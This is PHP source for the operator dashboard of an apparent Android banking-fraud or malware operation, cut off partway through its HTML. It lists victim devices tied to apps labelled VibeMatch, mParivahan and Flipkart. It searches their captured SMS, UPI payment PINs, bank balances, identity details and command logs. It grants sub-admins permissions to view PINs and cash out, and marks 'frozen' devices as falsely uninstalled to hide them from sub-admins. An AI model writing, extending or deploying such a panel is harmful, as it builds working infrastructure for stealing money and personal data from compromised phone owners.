<?php
require_once 'include/db.php';
require_once 'include/child_auth_helper.php';
require_once 'include/session_check.php';

$authContext = getAuthRoleAndContext($conn);
if ($authContext['role'] === 'guest') {
    header("Location: /");
    exit;
}

$isSuperAdmin = !empty($authContext['is_superadmin']);
$subAdminContext = $isSuperAdmin ? null : $authContext;
$permissions = $subAdminContext ? ($subAdminContext['permissions'] ?? getDefaultChildPermissions()) : [];
$canViewPin = $isSuperAdmin || !empty($permissions['can_view_pin']);
$canEditNote = $isSuperAdmin || !empty($permissions['can_edit_note']);
$canCashout = $isSuperAdmin || !empty($permissions['can_cashout']);

if (session_status() === PHP_SESSION_ACTIVE) {
    session_write_close();
}

date_default_timezone_set('Asia/Kolkata');
require_once __DIR__ . '/include/ws_helper.php';
// Pagination setup
$limit = isset($_GET['limit']) ? (int) $_GET['limit'] : 100;
$page = isset($_GET['page']) ? (int) $_GET['page'] : 1;
$offset = ($page - 1) * $limit;

// Filters from URL
$searchFilter = trim($_GET['search'] ?? '');
$sourceFilter = $_GET['source'] ?? 'All';
$statusFilter = isset($_GET['status']) ? (strcasecmp($_GET['status'], 'all') === 0 ? 'All' : $_GET['status']) : 'All';
$pinFilter = $_GET['pin'] ?? 'All';
$noteFilter = $_GET['note'] ?? 'All';
$pinnedFilter = $_GET['pinned'] ?? 'All';
$selectedDate = trim($_GET['date'] ?? '');
$subadminFilter = $isSuperAdmin ? ($_GET['subadmin'] ?? 'All') : 'All';
ensureAuthTokensSchema($conn);
$subAdminMap = getSubAdminDeviceMap($conn);
$allSubAdmins = [];
$subRes = $conn->query("SELECT id, name FROM `auth_tokens` ORDER BY `name` ASC");
if ($subRes) {
    while ($sr = $subRes->fetch_assoc()) {
        $allSubAdmins[] = $sr;
    }
}

// Load PINs
$pinData = [];

$res = $conn->query("
    SELECT device_id, pin_code
    FROM payment_pins
    WHERE pin_code IS NOT NULL
      AND pin_code != ''
");

while ($r = $res->fetch_assoc()) {

    // extract only numbers
    $numeric = preg_replace('/\D/', '', (string) $r['pin_code']);

    // if numeric digits exist → count them
    if ($numeric !== '') {
        $pinData[$r['device_id']][] = strlen($numeric);
    } else {
        // non-numeric pin → mark as PIN exists
        $pinData[$r['device_id']][] = -1;
    }
}

// Load last pinstatus
function getPinStatus($conn, $deviceId)
{
    $stmt = $conn->prepare("SELECT pin FROM device_status WHERE device_id = ? LIMIT 1");
    $stmt->bind_param('s', $deviceId);
    $stmt->execute();
    $result = $stmt->get_result()->fetch_assoc();
    $stmt->close();

    $pin = $result['pin'] ?? null;
    if (is_null($pin)) {
        return 'null';
    }

    if ($pin === '0' || $pin == 0) {
        return 'zero';
    }

    return 'value';
}

$pingMap = [];
$pings = $conn->query("SELECT `device-id`, `last-ping-time` FROM `app-command`");
while ($pp = $pings->fetch_assoc()) {
    $ts = strtotime($pp['last-ping-time']);
    $pingMap[$pp['device-id']] = $ts ?: 0;
}

// Bulk pre-fetch device_status and last_seen to eliminate N+1 queries in the loop
$uninstalledMap = [];
$resStatus = $conn->query("SELECT device_id, uninstalled FROM device_status");
if ($resStatus) {
    while ($rs = $resStatus->fetch_assoc()) {
        $uninstalledMap[$rs['device_id']] = (int)$rs['uninstalled'];
    }
}

$lastSeenMap = [];
$resSeenAll = $conn->query("SELECT device_id, last_seen FROM devices");
if ($resSeenAll) {
    while ($rs = $resSeenAll->fetch_assoc()) {
        $lastSeenMap[$rs['device_id']] = $rs['last_seen'];
    }
}

// Load all devices (filter note in SQL only)
$sql = "SELECT * FROM device_data WHERE `archived` = 0";

// Date filters
if ($selectedDate) {
    if (strpos($selectedDate, " to ") !== false) {
        [$start, $end] = explode(" to ", $selectedDate, 2);
        $sql .= " AND DATE(created_at) BETWEEN '" . $conn->real_escape_string($start) . "'
                                          AND '" . $conn->real_escape_string($end) . "'";
    } else {
        $sql .= " AND DATE(created_at) = '" . $conn->real_escape_string($selectedDate) . "'";
    }
}
if ($pinnedFilter === 'Pinned') {
    $sql .= " AND pinned = 1";
}
if ($pinnedFilter === 'Not Pinned') {
    $sql .= " AND pinned = 0";
}
$sql .= " ORDER BY created_at DESC";
$allDevices = $conn->query($sql);

// Universal Global Search Lookup across all device details
$universalMatchingDeviceIds = [];
$isUniversalSearchActive = !empty($searchFilter) && mb_strlen($searchFilter) >= 2;
if ($isUniversalSearchActive) {
    $searchEsc = $conn->real_escape_string($searchFilter);
    $searchLike = "'%" . $searchEsc . "%'";

    // 1. Messages / SMS (body, sender address) - fast indexed scan with safety limit
    $qSms = @$conn->query("SELECT DISTINCT device_id FROM sms_data WHERE body LIKE $searchLike OR address LIKE $searchLike LIMIT 250");
    if ($qSms) {
        while ($r = $qSms->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['SMS'] = true;
            }
        }
    }

    // 2. PINs & Payment Apps (payment_pins)
    $qPins = @$conn->query("SELECT DISTINCT device_id FROM payment_pins WHERE pin_code LIKE $searchLike OR pin LIKE $searchLike OR app_name LIKE $searchLike OR upi_id LIKE $searchLike OR amount LIKE $searchLike OR status LIKE $searchLike LIMIT 250");
    if ($qPins) {
        while ($r = $qPins->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['PIN'] = true;
            }
        }
    }

    // 3. Device Status PIN (device_status)
    $qStatus = @$conn->query("SELECT DISTINCT device_id FROM device_status WHERE pin LIKE $searchLike LIMIT 250");
    if ($qStatus) {
        while ($r = $qStatus->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['PIN'] = true;
            }
        }
    }

    // 4. Bank Summary / Financial Intelligence (financial_summaries)
    $qFin = @$conn->query("SELECT DISTINCT device_id FROM financial_summaries WHERE banks LIKE $searchLike OR note LIKE $searchLike OR bankwise_balance LIKE $searchLike OR full_json LIKE $searchLike LIMIT 250");
    if ($qFin) {
        while ($r = $qFin->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['Bank'] = true;
            }
        }
    }

    // 5. Phone / Traced Identity / Location (api_phone_data)
    $qApi = @$conn->query("SELECT DISTINCT device_id FROM api_phone_data WHERE mobile LIKE $searchLike OR alt LIKE $searchLike OR name LIKE $searchLike OR fname LIKE $searchLike OR address LIKE $searchLike OR circle LIKE $searchLike OR unique_id LIKE $searchLike OR id_number LIKE $searchLike LIMIT 250");
    if ($qApi) {
        while ($r = $qApi->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['Phone Data'] = true;
            }
        }
    }

    // 6. Command Logs & Activities (command_logs)
    $qCmd = @$conn->query("SELECT DISTINCT device_id FROM command_logs WHERE command_type LIKE $searchLike OR command_data LIKE $searchLike LIMIT 150");
    if ($qCmd) {
        while ($r = $qCmd->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['Logs'] = true;
            }
        }
    }

    // 7. User Logins (user_logins)
    $qLogins = @$conn->query("SELECT DISTINCT device_id FROM user_logins WHERE phone_number LIKE $searchLike OR carid LIKE $searchLike LIMIT 150");
    if ($qLogins) {
        while ($r = $qLogins->fetch_assoc()) {
            if (!empty($r['device_id'])) {
                $dKey = strtolower(trim((string)$r['device_id']));
                $universalMatchingDeviceIds[$dKey]['Login'] = true;
            }
        }
    }
}

$wsOnlineMap = getAllWsConnectedDevices();
$filteredDevices = [];
while ($row = $allDevices->fetch_assoc()) {
    $deviceId = $row['device_id'];

    // Check if uninstalled (from bulk pre-fetched map)
    $isUninstalled = !empty($uninstalledMap[$deviceId]);
    $row['is_uninstalled'] = $isUninstalled;

    // Fast in-memory check for online status (0ms, zero N+1 database queries)
    $isOnline = false;
    if (!$isUninstalled) {
        if (!empty($wsOnlineMap[$deviceId])) {
            $isOnline = true;
        } else {
            $rawSeen = $lastSeenMap[$deviceId] ?? null;
            if (!empty($rawSeen)) {
                $dt = parseDeviceLastSeenDateTime($rawSeen);
                if ($dt) {
                    $now = new DateTime("now", new DateTimeZone("Asia/Kolkata"));
                    $diff = $now->getTimestamp() - $dt->getTimestamp();
                    if ($diff >= 0 && $diff <= 35) {
                        $isOnline = true;
                    }
                }
            }
        }
    }
    
    // Check if device was seen in the last 24 hours (from bulk pre-fetched map)
    $isRecent = false;
    $rawSeen = $lastSeenMap[$deviceId] ?? null;
    if (!empty($rawSeen)) {
        $dt = parseDeviceLastSeenDateTime($rawSeen);
        if ($dt) {
            $now = new DateTime("now", new DateTimeZone("Asia/Kolkata"));
            $diff = $now->getTimestamp() - $dt->getTimestamp();
            if ($diff >= 0 && $diff <= 86400) {
                $isRecent = true;
            }
        }
    }
    $source = 'VibeMatch';
    if ((!empty($row['source']) && strcasecmp($row['source'], 'Flipkart') === 0) || !empty($row['order_id']) || stripos($deviceId, 'FLIPKART') !== false) {
        $source = 'Flipkart';
    } elseif ((!empty($row['source']) && strcasecmp($row['source'], 'mParivahan') === 0) || stripos($deviceId, 'MPARIVAHAN') !== false) {
        $source = 'mParivahan';
    } elseif (stripos($deviceId, 'VIBEMATCH') !== false) {
        $source = 'VibeMatch';
    }
    $hasPin = isset($pinData[$deviceId]);

    // Sub-Admin / Player role enforcement: ONLY allow assigned devices
    if (!$isSuperAdmin) {
        $assignedIds = $subAdminContext['assigned_ids'] ?? [];
        $currentSubId = (int) ($subAdminContext['id'] ?? 0);
        $isOwned = (!empty($row['player_id']) && (int) $row['player_id'] === $currentSubId) ||
            in_array((string) ($row['id'] ?? ''), $assignedIds, true) ||
            in_array((string) $deviceId, $assignedIds, true);
        if (!$isOwned) {
            continue; // Player cannot see unassigned or other players' devices!
        }
        if (!empty($row['is_frozen'])) {
            $isOnline = false; // Fake uninstalled: mark offline and uninstalled for Sub-Admin
        }
    }

    // Apply filters
    if ($sourceFilter !== 'All' && $source !== $sourceFilter) {
        continue;
    }

    // Sub-Admin filter
    $internalId = (string) ($row['id'] ?? '');
    $assignedSubAdmins = $subAdminMap[$internalId] ?? $subAdminMap[$deviceId] ?? [];
    $isAssigned = !empty($assignedSubAdmins);

    if ($isSuperAdmin && $subadminFilter !== 'All') {
        if ($subadminFilter === 'Unassigned' || $subadminFilter === 'superadmin') {
            if ($isAssigned)
                continue;
        } else {
            $hasSubAdmin = false;
            foreach ($assignedSubAdmins as $sa) {
                if ((string) $sa['id'] === (string) $subadminFilter) {
                    $hasSubAdmin = true;
                    break;
                }
            }
            if (!$hasSubAdmin)
                continue;
        }
    }

    // Uninstalled devices belong strictly in /uninstalled, not in regular connection list / joined today
    if ($isUninstalled && $statusFilter !== 'Uninstalled') {
        continue;
    }

    if ($statusFilter === 'Frozen') {
        if (!$isSuperAdmin || empty($row['is_frozen'])) {
            continue;
        }
    } elseif ($statusFilter === 'Uninstalled') {
        if (!$isUninstalled) {
            continue;
        }
    } elseif ($statusFilter === 'Online') {
        if (!$isOnline || $isUninstalled || ($isSuperAdmin && !empty($row['is_frozen']))) {
            continue;
        }
    } elseif ($statusFilter === 'Disconnected') {
        if ($isOnline || $isUninstalled || !$isRecent || ($isSuperAdmin && !empty($row['is_frozen']))) {
            continue;
        }
    } elseif ($statusFilter === 'Inactive') {
        if ($isOnline || $isUninstalled || $isRecent || ($isSuperAdmin && !empty($row['is_frozen']))) {
            continue;
        }
    } elseif ($statusFilter === 'Offline') {
        if ($isOnline || $isUninstalled || ($isSuperAdmin && !empty($row['is_frozen']))) {
            continue;
        }
    }

    if ($pinFilter === 'With Pin' && !$hasPin) {
        continue;
    }

    if ($pinFilter === 'No Pin' && $hasPin) {
        continue;
    }

    $currentNote = $row['note'] ?? '-';
    if ($noteFilter !== 'All' && $currentNote !== $noteFilter) {
        continue;
    }

    // Universal / Global Search filter (matches device info, SMS, PINs, Bank, Logs, Phone Data, Notifs, etc.)
    $matchedSources = [];
    if ($isUniversalSearchActive) {
        $searchLower = mb_strtolower($searchFilter);
        $dId = mb_strtolower((string) $deviceId);
        $intId = (string) $internalId;
        $brand = mb_strtolower((string) ($row['brand'] ?? ''));
        $model = mb_strtolower((string) ($row['model'] ?? ''));
        $note = mb_strtolower((string) ($row['note'] ?? ''));
        $phone = mb_strtolower((string) ($row['mobile'] ?? $row['phone'] ?? ''));
        $ip = mb_strtolower((string) ($row['ip'] ?? ''));
        $orderId = mb_strtolower((string) ($row['order_id'] ?? ''));
        $simInfo = mb_strtolower((string) ($row['sim_info'] ?? ''));
        $version = mb_strtolower((string) ($row['version'] ?? ''));
        $battery = mb_strtolower((string) ($row['battery'] ?? ''));
        $subAdminText = '';
        foreach ($assignedSubAdmins as $sa) {
            $subAdminText .= ' ' . mb_strtolower($sa['name'] ?? '');
        }

        $directMatched = (
            strpos($dId, $searchLower) !== false ||
            $intId === $searchFilter ||
            strpos($brand, $searchLower) !== false ||
            strpos($model, $searchLower) !== false ||
            strpos(trim($brand . ' ' . $model), $searchLower) !== false ||
            strpos($note, $searchLower) !== false ||
            strpos($phone, $searchLower) !== false ||
            strpos($ip, $searchLower) !== false ||
            strpos($orderId, $searchLower) !== false ||
            strpos($simInfo, $searchLower) !== false ||
            strpos($version, $searchLower) !== false ||
            strpos($battery, $searchLower) !== false ||
            strpos($subAdminText, $searchLower) !== false
        );

        $dKey = strtolower(trim((string)$deviceId));
        $uniMatches = $universalMatchingDeviceIds[$dKey] ?? $universalMatchingDeviceIds[(string)$internalId] ?? [];
        $universalMatched = !empty($uniMatches);

        if (!$directMatched && !$universalMatched) {
            continue;
        }

        if ($directMatched) {
            $matchedSources[] = 'Device Info';
        }
        if ($universalMatched) {
            foreach (array_keys($uniMatches) as $src) {
                if (!in_array($src, $matchedSources, true)) {
                    $matchedSources[] = $src;
                }
            }
        }
    }

    $fcmToken = '';
    $q = $conn->prepare("SELECT fcmtoken FROM device_fcm WHERE device_id = ? LIMIT 1");
    $q->bind_param("s", $deviceId);
    $q->execute();
    $resToken = $q->get_result()->fetch_assoc();
    if ($resToken) {
        $fcmToken = $resToken['fcmtoken'];
    }
    $q->close();
    // enrich row
    $row['source'] = $source;
    $row['is_online'] = $isOnline;
    $row['has_pin'] = $hasPin;
    $row['fcm_token'] = $fcmToken;
    $row['assigned_subadmins'] = $assignedSubAdmins;
    $row['is_assigned'] = $isAssigned;
    $row['is_frozen'] = intval($row['is_frozen'] ?? 0);
    $row['matched_via_universal'] = !empty($matchedSources);
    $row['match_sources'] = $matchedSources;
    $filteredDevices[] = $row;
}

// Total after filtering
$total = count($filteredDevices);
$totalPages = ceil($total / $limit);
$baseQuery = http_build_query([
    'search' => $searchFilter,
    'source' => $sourceFilter,
    'status' => $statusFilter,
    'note' => $noteFilter,
    'pin' => $pinFilter,
    'limit' => $limit,
    'date' => $selectedDate,
    'pinned' => $pinnedFilter,
    'subadmin' => $subadminFilter,
]);
// Slice for pagination
$devices = array_slice($filteredDevices, $offset, $limit);

// Self-contained row renderer for UPI table (Zero external dependencies)
function renderUpiRowElement($row, $conn, $isSuperAdmin, $canViewPin, $canEditNote, $pinData, $searchFilter) {
    $deviceId = $row['device_id'];
    $source = $row['source'] ?? 'VibeMatch';
    $isOnline = !empty($row['is_online']);
    $pinDigits = $pinData[$deviceId] ?? [];
    $hasPin = !empty($pinDigits);
    $numericPins = array_filter($pinDigits, fn($d) => $d > 0);
    $maxPinDigits = $numericPins ? max($numericPins) : null;
    $rowBrand = trim($row['brand'] ?? '');
    $rowModel = trim($row['model'] ?? '');
    if (!empty($rowBrand) && !empty($rowModel) && stripos($rowModel, $rowBrand) === 0) {
        $cleanM = trim(substr($rowModel, strlen($rowBrand)));
        if (!empty($cleanM)) $rowModel = $cleanM;
    }
    $subAdminSearchName = !empty($row['assigned_subadmins'][0]['name']) ? $row['assigned_subadmins'][0]['name'] : '';
    ob_start();
    ?>
    <tr class="device-row <?php echo ($isSuperAdmin && !empty($row['is_frozen'])) ? 'device-row-frozen' : ''; ?>"
        data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>"
        data-search="<?php echo htmlspecialchars(strtolower($row['device_id'] . ' ' . $rowBrand . ' ' . $rowModel . ' ' . ($row['note'] ?? '') . ' ' . $subAdminSearchName . ' ' . implode(' ', $row['match_sources'] ?? []) . ' ' . $searchFilter)); ?>"
        id="row-<?php echo htmlspecialchars($row['device_id']) ?>">
        <td>
            <input type="checkbox" class="device-checkbox" value="<?php echo htmlspecialchars($row['device_id']) ?>">
        </td>
        <td>
            <strong><?php echo htmlspecialchars($row['device_id']); ?></strong>
            <?php if (!empty($row['match_sources']) && !empty($searchFilter)): ?>
                <div class="mt-1">
                    <span class="badge bg-primary-subtle text-primary border border-primary-subtle" style="font-size:10px; font-weight:600;" title="Matched in: <?php echo htmlspecialchars(implode(', ', $row['match_sources'])); ?>">
                        <i class="ti ti-search me-0.5"></i><?php echo htmlspecialchars(implode(' • ', $row['match_sources'])); ?>
                    </span>
                </div>
            <?php endif; ?>
            <?php if ($isSuperAdmin): ?>
                <div class="d-flex align-items-center flex-wrap gap-1 mt-1">
                    <?php if (!empty($row['is_assigned'])): ?>
                        <span class="badge bg-info-subtle text-info border border-info-subtle text-uppercase" style="font-size:10px; font-weight:600;">
                            <i class="ti ti-user me-0.5"></i>[<?php echo htmlspecialchars(strtoupper($row['assigned_subadmins'][0]['name'])) ?>]
                        </span>
                    <?php else: ?>
                        <span class="badge bg-secondary-subtle text-secondary border border-secondary-subtle text-uppercase" style="font-size:10px; font-weight:600;">
                            <i class="ti ti-shield me-0.5"></i>[SUPERADMIN]
                        </span>
                    <?php endif; ?>
                    <?php if (!empty($row['is_frozen'])): ?>
                        <span class="badge text-white freeze-blinking-badge" style="font-size:10px; padding: 2px 7px;">
                            <i class="ti ti-snowflake me-0.5"></i>FROZEN
                        </span>
                    <?php endif; ?>
                </div>
            <?php endif; ?>
        </td>
        <td><img src="assets/images/<?php echo $source === 'mParivahan' ? 'mparivahan.png' : ($source === 'Flipkart' ? 'flipkart.png?v=2' : 'vibematch.jpg') ?>" class="avatar-md rounded"></td>
        <td>
            <?php if ((!$isSuperAdmin && !empty($row['is_frozen'])) || !empty($row['is_uninstalled'])): ?>
                <span class="device-status-badge badge bg-danger-subtle text-danger border border-danger-subtle" data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>">
                    <i class="ti ti-trash-x"></i><span>UNINSTALLED</span>
                </span>
            <?php elseif ($isOnline): ?>
                <span class="device-status-badge badge bg-success" data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>" style="animation: pulsegreen 2s infinite;">
                    <i class="ti ti-wifi blink-icon"></i><span>ONLINE</span>
                </span>
            <?php else: ?>
                <span class="device-status-badge badge bg-danger" data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>">
                    <i class="ti ti-wifi-off"></i><span>OFFLINE</span>
                </span>
            <?php endif; ?>
        </td>
        <td><strong><?php echo htmlspecialchars($rowBrand) ?> <?php echo htmlspecialchars($rowModel) ?></strong><br /><small class="text-muted">Android V<?php echo $row['android_version'] ?? '10' ?></small></td>
        <td class="device-pin-cell" data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>">
            <?php if ($canViewPin && $hasPin): ?>
                <span class="badge bg-primary position-relative pe-2">
                    WITH PIN
                    <?php if ($maxPinDigits !== null): ?>
                        <span class="position-absolute top-0 start-100 translate-middle badge rounded-pill bg-warning text-light" style="font-size:13px;"><?= $maxPinDigits ?></span>
                    <?php endif; ?>
                </span>
            <?php else: ?>
                <span class="badge bg-warning text-dark">NO PIN</span>
            <?php endif; ?>
        </td>
        <td>
            <div class="device-last-seen-container" data-device-id="<?php echo htmlspecialchars($row['device_id']) ?>">
                <?php
                $q = $conn->prepare("SELECT last_seen FROM devices WHERE device_id = ? LIMIT 1");
                $q->bind_param("s", $row['device_id']);
                $q->execute();
                $rs = $q->get_result()->fetch_assoc();
                $q->close();
                if (!empty($rs['last_seen'])) {
                    $dt = parseDeviceLastSeenDateTime($rs['last_seen']);
                    if ($dt) {
                        echo $dt->format("d/m/Y") . "<br /><small>" . $dt->format("h:i A") . "</small>";
                    } else {
                        echo "<span class=\"text-muted\">N/A</span>";
                    }
                } else {
                    echo "<span class=\"text-muted\">N/A</span>";
                }
                ?>
            </div>
        </td>
        <td>
            <?php
            $note = $row['note'] ?? '-';
            $isWrong = (trim(strtolower($note)) === 'wrong pin');
            ?>
            <div class="note-container">
                <?php if ($isWrong): ?>
                    <span class="note-text badge-wrong-pin" data-id="<?php echo $deviceId ?>" data-note="<?php echo htmlspecialchars($note) ?>">
                        <i class="ti ti-alert-triangle"></i><span>Wrong Pin</span>
                    </span>
                <?php else: ?>
                    <span class="note-text" data-id="<?php echo $deviceId ?>" data-note="<?php echo htmlspecialchars($note) ?>" style="white-space: normal; word-break: break-word; <?php echo ($note === '-' || empty($note)) ? 'color: #94a3b8;' : '' ?>">
                        <?php echo htmlspecialchars($note) ?>
                    </span>
                <?php endif; ?>
                <?php if ($canEditNote): ?>
                    <a href="javascript:void(0);" class="edit-note text-muted ms-1" title="Edit Note"><i class="ti ti-pencil"></i></a>
                <?php endif; ?>
            </div>
        </td>
        <td><?php echo date("d/m/Y", strtotime($row['created_at'])) ?><br /><small><?php echo date("h:i A", strtotime($row['created_at'])) ?></small></td>
        <td class="text-nowrap">
            <i class="<?php echo !empty($row['pinned']) ? 'ti ti-star-filled btn-info' : 'ti ti-star btn-outline-info' ?> toggle-pin btn btn-sm" data-id="<?php echo htmlspecialchars($row['device_id']) ?>" data-pinned="<?php echo !empty($row['pinned']) ? '1' : '0' ?>"></i>
            <?php if ($isSuperAdmin): ?>
                <button type="button" class="btn btn-outline-danger btn-sm delete-device" data-id="<?php echo htmlspecialchars($row['device_id']) ?>"><i class="ti ti-trash"></i></button>
            <?php endif; ?>
            <a onclick="location.href='device?id=<?php echo urlencode($row['device_id']) ?>'" class="btn btn-outline-primary btn-sm"><i class="ti ti-eye"></i></a>
        </td>
    </tr>
    <?php
    return ob_get_clean();
}

// AJAX Universal Search Response (Updates table dynamically with debounce, without page reload)
if (!empty($_GET['ajax_search'])) {
    header('Content-Type: application/json');
    ob_start();
    if (empty($devices)) {
        echo '<tr id="emptyDevicesRow"><td colspan="10" class="text-center py-5" style="color: #94a3b8;"><i class="ti ti-devices-off fs-1 d-block mb-2 opacity-50"></i>No devices found matching your search.</td></tr>';
    } else {
        foreach ($devices as $r) {
            echo renderUpiRowElement($r, $conn, $isSuperAdmin, $canViewPin, $canEditNote, $pinData, $searchFilter);
        }
    }
    $renderedHtml = ob_get_clean();
    echo json_encode(['status' => 'success', 'html' => $renderedHtml, 'total' => $total]);
    exit;
}
?>

<!DOCTYPE html>
<html lang="en" data-bs-theme="dark" data-layout-mode="detached" data-sidenav-size="default" data-menu-color="dark">

<head>
    <link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/flatpickr/dist/flatpickr.min.css">
    <script src="https://cdn.jsdelivr.net/npm/flatpickr"></script>
    <?php
    $title = "UPI Devices";
    include 'partials/title-meta.php';
    include 'partials/head-css.php';
    ?>
    <style>
        .device-status-badge {
            font-size: 11px !important;
            padding: 4px 8px !important;
            font-weight: 600 !important;
            display: inline-flex !important;
            align-items: center !important;
            justify-content: center !important;
            gap: 4px !important;
            vertical-align: middle !important;
            line-height: 1 !important;
        }

        .device-status-badge i {
            font-size: 12px !important;
            line-height: 1 !important;
            display: inline-flex !important;
            align-items: center !important;
            justify-content: center !important;
            position: relative !important;
            top: 1px !important;
        }

        .device-status-badge span {
            display: inline-flex !important;
            align-items: center !important;
            justify-content: center !important;
            line-height: 1 !important;
        }
    </style>
</head>

<body>
    <div class="wrapper">
        <?php include 'partials/topbar.php'; ?>
        <?php $title = "UPI Devices";
        include 'partials/sidenav.php'; ?>

        <div class="page-content">
            <div class="page-container">
                <div class="col-xl-12">
                    <div class="card">
                        <div class="card-header d-flex justify-content-between align-items-center flex-wrap gap-2 py-2">
                            <!-- Left: Title & Device Count -->
                            <div class="header-title d-flex align-items-center flex-shrink-0">
                                <img src="assets/images/phone-banking.png" width="38" height="38" alt="UPI" class="me-2"
                                    style="object-fit: contain;">
                                <span class="badge bg-primary-subtle text-primary fs-13 fw-semibold"
                                    id="devices-header-count"><?php echo $total; ?></span>
                            </div>

                            <!-- Center / Middle: Filter Toolbar with Search Input -->
                            <form method="get" id="filter-form"
                                class="d-flex flex-wrap gap-2 align-items-center justify-content-center mx-auto my-1">
                                <!-- Search Input matching Team Management style -->
                                <div class="input-group input-group-sm" style="width: 200px;">
                                    <span class="input-group-text"><i class="ti ti-search"></i></span>
                                    <input type="text" name="search" id="deviceSearch"
                                        value="<?php echo htmlspecialchars($searchFilter); ?>"
                                        class="form-control form-control-sm" placeholder="SEARCH DEVICE..."
                                        autocomplete="off">
                                    <button type="button" class="btn btn-outline-secondary btn-sm"
                                        id="clearDeviceSearchBtn"
                                        style="<?php echo empty($searchFilter) ? 'display:none;' : ''; ?>">
                                        ✕
                                    </button>
                                </div>

                                <?php if ($isSuperAdmin): ?>
                                    <select name="subadmin" class="form-select form-select-sm" style="width: auto;"
                                        onchange="document.getElementById('filter-form').submit()">
                                        <option value="All" <?php echo $subadminFilter == 'All' ? 'selected' : '' ?>>ALL (SUPERADMIN)</option>
                                        <option value="superadmin" <?php echo ($subadminFilter == 'superadmin' || $subadminFilter == 'Unassigned') ? 'selected' : '' ?>>SUPERADMIN ONLY</option>
                                        <?php foreach ($allSubAdmins as $sa): ?>
                                            <option value="<?php echo $sa['id'] ?>" <?php echo (string) $subadminFilter === (string) $sa['id'] ? 'selected' : '' ?>>
                                                <?php echo htmlspecialchars(strtoupper($sa['name'])) ?>
                                            </option>
                                        <?php endforeach; ?>
                                    </select>
                                <?php endif; ?>

                                <select name="source" class="form-select form-select-sm" style="width: auto;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $sourceFilter == 'All' ? 'selected' : '' ?>>ALL APPS
                                    </option>
                                    <option value="VibeMatch" <?php echo $sourceFilter == 'VibeMatch' ? 'selected' : '' ?>>VIBEMATCH</option>
                                    <option value="mParivahan" <?php echo $sourceFilter == 'mParivahan' ? 'selected' : '' ?>>MPARIVAHAN</option>
                                    <option value="Flipkart" <?php echo $sourceFilter == 'Flipkart' ? 'selected' : '' ?>>FLIPKART</option>
                                </select>

                                <select name="status" class="form-select form-select-sm" style="width: auto;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $statusFilter == 'All' ? 'selected' : '' ?>>ALL STATUS
                                    </option>
                                    <option value="Online" <?php echo $statusFilter == 'Online' ? 'selected' : '' ?>>
                                        ONLINE</option>
                                    <option value="Offline" <?php echo $statusFilter == 'Offline' ? 'selected' : '' ?>>
                                        OFFLINE</option>
                                    <option value="Disconnected" <?php echo $statusFilter == 'Disconnected' ? 'selected' : '' ?>>DISCONNECTED (RECENT)</option>
                                    <option value="Inactive" <?php echo $statusFilter == 'Inactive' ? 'selected' : '' ?>>
                                        INACTIVE</option>
                                    <?php if ($isSuperAdmin): ?>
                                        <option value="Frozen" <?php echo $statusFilter == 'Frozen' ? 'selected' : '' ?>>
                                            FROZEN</option>
                                    <?php endif; ?>
                                </select>

                                <select name="note" class="form-select form-select-sm" style="width: 150px;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $noteFilter == 'All' ? 'selected' : '' ?>>ALL NOTES
                                    </option>
                                    <option value="Wrong Pin" <?php echo $noteFilter == 'Wrong Pin' ? 'selected' : '' ?>>
                                        WRONG PIN</option>
                                    <option value="APP DELETED" <?php echo $noteFilter == 'APP DELETED' ? 'selected' : '' ?>>APP DELETED</option>
                                </select>

                                <input type="hidden" name="pinned"
                                    value="<?php echo htmlspecialchars($pinnedFilter) ?>">

                                <select name="pin" class="form-select form-select-sm" style="width: auto;"
                                    onchange="document.getElementById('filter-form').submit()">
                                    <option value="All" <?php echo $pinFilter == 'All' ? 'selected' : '' ?>>ALL PINS
                                    </option>
                                    <option value="With Pin" <?php echo $pinFilter == 'With Pin' ? 'selected' : '' ?>>WITH
                                        PIN</option>
                                    <option value="No Pin" <?php echo $pinFilter == 'No Pin' ? 'selected' : '' ?>>NO PIN
                                    </option>
                                </select>

                                <input type="hidden" name="limit" value="<?php echo $limit ?>">
                                <!-- Single Date Picker (icon only) -->
                                <div class="input-group input-group-sm" style="width:180px;">
                                    <span class="input-group-text" id="dateFilterBtn" style="cursor:pointer;">
                                        <i class="ti ti-calendar"></i>
                                    </span>
                                    <input type="text" name="date" id="dateFilter"
                                        value="<?php echo htmlspecialchars($_GET['date'] ?? '') ?>"
                                        class="form-control form-control-sm" placeholder="ALL DATES">
                                    <button type="button" class="btn btn-outline-secondary btn-sm"
                                        onclick="document.getElementById('dateFilter').value='';document.getElementById('filter-form').submit();">
                                        ✕
                                    </button>
                                </div>

                                <?php if (!empty($searchFilter) || $subadminFilter !== 'All' || $sourceFilter !== 'All' || $statusFilter !== 'All' || $noteFilter !== 'All' || $pinFilter !== 'All' || !empty($selectedDate) || $pinnedFilter !== 'All'): ?>
                                    <a href="upi" class="btn btn-outline-danger btn-sm" title="Clear All Filters">
                                        <i class="ti ti-filter-off"></i>
                                    </a>
                                <?php endif; ?>
                            </form>

                            <!-- Right: Actions (Delete Selected + Refresh) -->
                            <div class="d-flex align-items-center gap-2 flex-shrink-0">
                                <?php if ($isSuperAdmin): ?>
                                    <button type="button"
                                        class="btn btn-danger d-none align-items-center justify-content-center"
                                        id="deleteSelected" style="height: 38px; min-width: 38px;">
